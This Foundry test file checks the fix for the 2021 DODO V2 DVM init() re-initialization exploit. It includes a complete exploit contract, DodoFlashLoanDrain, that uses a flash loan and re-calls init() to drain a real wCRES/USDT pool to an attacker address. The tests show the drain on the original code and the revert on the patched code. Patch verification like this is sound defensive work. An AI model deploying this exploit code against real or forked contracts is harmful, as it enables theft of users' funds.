// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DODO V2 DVM init() exploit (March 2021).
//
// The fix (patch/fix.diff): DVM.init() starts with
//     require(address(_BASE_TOKEN_) == address(0), "DVM_INITIALIZED");
// so it only runs on a fresh clone. This is DODO's own fix (contractV2 commit 01c5447,
// a "DVM_INITIALIZED" re-init guard), keyed on state init() always writes instead of a
// new storage flag, so it also holds on pools initialized before the fix.
// The patched runtime in patch/runtime/<address>.hex is the patched DVM source compiled
// with the on-chain contract's exact settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. The wCRES/USDT pool 0x051e... is an EIP-1167 clone that delegatecalls into that
// implementation address.
//
// Run: _shared/run_poc.sh 2021-03-dodo_flashloan_exp --match-path test/dodo_flashloan_patch.sol -vv

interface IERC20Lite {
    function balanceOf(address) external view returns (uint256);
    // USDT's approve/transfer return nothing.
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
    function init(
        address maintainer,
        address baseTokenAddress,
        address quoteTokenAddress,
        uint256 lpFeeRate,
        address mtFeeRateModel,
        uint256 i,
        uint256 k,
        bool isOpenTWAP
    ) external;
    function sellQuote(address to) external returns (uint256 receiveBaseAmount);
    function _BASE_TOKEN_() external view returns (address);
    function _QUOTE_TOKEN_() external view returns (address);
    function _I_() external view returns (uint256);
    function _K_() external view returns (uint256);
    function getVaultReserve() external view returns (uint256 baseReserve, uint256 quoteReserve);
}

interface IUniswapV2Router02 {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

/// The Playground's exploit contract (scripts/poc-configs/synthetic/DodoFlashLoanDrain.sol,
/// a copy of the inline attack in test/dodo_flashloan_exp.sol), so the same attack runs
/// against both versions.
contract DodoFlashLoanDrain {
    address constant ATTACKER = 0x368A6558211E0a833b30c7C46C63733CAB251FC2;
    address constant DVM = 0x051EBD717311350f1684f89335bed4ABd083a2b6;
    address constant WCRES = 0xa0afAA285Ce85974c3C881256cB7F225e3A1178a;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant MAINTAINER = 0x95C4F5b83aA70810D4f142d58e5F7242Bd891CB0;
    address constant MT_FEE_RATE_MODEL = 0x5e84190a270333aCe5B9202a3F4ceBf11b81bB01;

    IERC20Lite constant usdt = IERC20Lite(USDT);

    function run() external {
        uint256 usdtToBorrow = usdt.balanceOf(DVM);
        require(usdtToBorrow > 0, "empty pool");
        IDVM(DVM).flashLoan(0, usdtToBorrow, address(this), "x");
    }

    function DVMFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        IDVM(DVM).init(MAINTAINER, USDT, WCRES, 0, MT_FEE_RATE_MODEL, 1, 0, false);

        uint256 usdtForSwap = 10_000_000_000; // 10,000 USDT
        usdt.approve(ROUTER, usdtForSwap);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = WCRES;
        IUniswapV2Router02(ROUTER).swapExactTokensForTokens(usdtForSwap, 1, path, DVM, block.timestamp + 100);

        uint256 usdtBal = usdt.balanceOf(address(this));
        if (usdtBal > 0) usdt.transfer(ATTACKER, usdtBal);
    }
}

/// An honest flash borrower: borrows USDT and pays it straight back in the callback.
contract HonestBorrower {
    IDVM constant DVM = IDVM(0x051EBD717311350f1684f89335bed4ABd083a2b6);
    IERC20Lite constant USDT = IERC20Lite(0xdAC17F958D2ee523a2206206994597C13D831ec7);

    function borrow(uint256 amount) external {
        DVM.flashLoan(0, amount, address(this), "x");
    }

    function DVMFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        require(USDT.balanceOf(address(this)) == quoteAmount, "loan not received");
        USDT.transfer(address(DVM), quoteAmount);
    }
}

contract DodoFlashloanPatchTest is Test {
    IDVM constant DVM = IDVM(0x051EBD717311350f1684f89335bed4ABd083a2b6); // wCRES/USDT pool (clone)
    address constant DVM_IMPL = 0x2BBD66fC4898242BDBD2583BBe1d76E8b8f71445; // DVM logic
    IERC20Lite constant USDT = IERC20Lite(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20Lite constant WCRES = IERC20Lite(0xa0afAA285Ce85974c3C881256cB7F225e3A1178a);
    address constant ATTACKER = 0x368A6558211E0a833b30c7C46C63733CAB251FC2;
    address constant MAINTAINER = 0x95C4F5b83aA70810D4f142d58e5F7242Bd891CB0;
    address constant MT_FEE_RATE_MODEL = 0x5e84190a270333aCe5B9202a3F4ceBf11b81bB01;
    string constant PATCHED_RUNTIME = "patch/runtime/0x2bbd66fc4898242bdbd2583bbe1d76e8b8f71445.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 12_000_000);
        vm.label(address(DVM), "DVM pool (wCRES/USDT)");
        vm.label(DVM_IMPL, "DVM implementation");
    }

    function _applyPatch() internal {
        vm.etch(DVM_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original DVM the attack drains the pool's USDT.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = USDT.balanceOf(address(DVM));
        uint256 attackerBefore = USDT.balanceOf(ATTACKER);
        new DodoFlashLoanDrain().run();
        uint256 gain = USDT.balanceOf(ATTACKER) - attackerBefore;
        emit log_named_decimal_uint("vulnerable: pool USDT before", poolBefore, 6);
        emit log_named_decimal_uint("vulnerable: pool USDT after", USDT.balanceOf(address(DVM)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDT gain", gain, 6);
        assertEq(gain, 1_140_965_863_028, "attacker keeps borrowed USDT minus the 10k swap");
        assertEq(USDT.balanceOf(address(DVM)), 0, "pool USDT drained");
        assertEq(DVM._BASE_TOKEN_(), address(USDT), "token roles were swapped");
    }

    /// Patched: the re-init reverts, the flash loan unwinds, the pool keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdtBefore = USDT.balanceOf(address(DVM));
        uint256 poolWcresBefore = WCRES.balanceOf(address(DVM));
        uint256 attackerBefore = USDT.balanceOf(ATTACKER);
        DodoFlashLoanDrain exploit = new DodoFlashLoanDrain();

        vm.expectRevert(bytes("DVM_INITIALIZED"));
        exploit.run();

        emit log_named_decimal_uint("patched: pool USDT after", USDT.balanceOf(address(DVM)), 6);
        emit log_named_decimal_uint("patched: attacker USDT gain", USDT.balanceOf(ATTACKER) - attackerBefore, 6);
        assertEq(USDT.balanceOf(address(DVM)), poolUsdtBefore, "pool keeps its USDT");
        assertEq(WCRES.balanceOf(address(DVM)), poolWcresBefore, "pool keeps its wCRES");
        assertEq(USDT.balanceOf(ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(DVM._BASE_TOKEN_(), address(WCRES), "base token unchanged");
        assertEq(DVM._QUOTE_TOKEN_(), address(USDT), "quote token unchanged");
    }

    /// The factory flow still works: a fresh clone of the patched DVM initializes once,
    /// and a second init() on it reverts.
    function test_patched_freshPoolInitializesOnce() public {
        _applyPatch();
        address clone = _clone(DVM_IMPL);
        IDVM pool = IDVM(clone);
        pool.init(MAINTAINER, address(WCRES), address(USDT), 3e15, MT_FEE_RATE_MODEL, 1e6, 1e18, false);
        assertEq(pool._BASE_TOKEN_(), address(WCRES));
        assertEq(pool._QUOTE_TOKEN_(), address(USDT));
        assertEq(pool._I_(), 1e6);
        assertEq(pool._K_(), 1e18);

        vm.expectRevert(bytes("DVM_INITIALIZED"));
        pool.init(MAINTAINER, address(USDT), address(WCRES), 0, MT_FEE_RATE_MODEL, 1, 0, false);
        assertEq(pool._BASE_TOKEN_(), address(WCRES), "roles unchanged after rejected re-init");
    }

    /// The live pool still serves honest users: a repaid flash loan settles and a trade pays out.
    function test_patched_flashLoanAndTradeStillWork() public {
        _applyPatch();
        uint256 poolUsdtBefore = USDT.balanceOf(address(DVM));

        HonestBorrower borrower = new HonestBorrower();
        borrower.borrow(100_000e6);
        assertEq(USDT.balanceOf(address(DVM)), poolUsdtBefore, "repaid flash loan settles");

        address trader = makeAddr("trader");
        deal(address(USDT), trader, 1_000e6);
        vm.startPrank(trader);
        USDT.transfer(address(DVM), 1_000e6);
        uint256 got = DVM.sellQuote(trader);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: wCRES received for 1,000 USDT", got, 18);
        assertGt(got, 0, "trade pays out");
        assertEq(WCRES.balanceOf(trader), got, "trader received wCRES");
        (, uint256 quoteReserve) = DVM.getVaultReserve();
        assertEq(quoteReserve, poolUsdtBefore + 1_000e6, "reserves synced");
    }

    function _clone(address impl) internal returns (address instance) {
        bytes memory code = abi.encodePacked(
            hex"3d602d80600a3d3981f3363d3d373d3d3d363d73", impl, hex"5af43d82803e903d91602b57fd5bf3"
        );
        assembly {
            instance := create(0, add(code, 0x20), mload(code))
        }
        require(instance != address(0), "clone failed");
    }
}
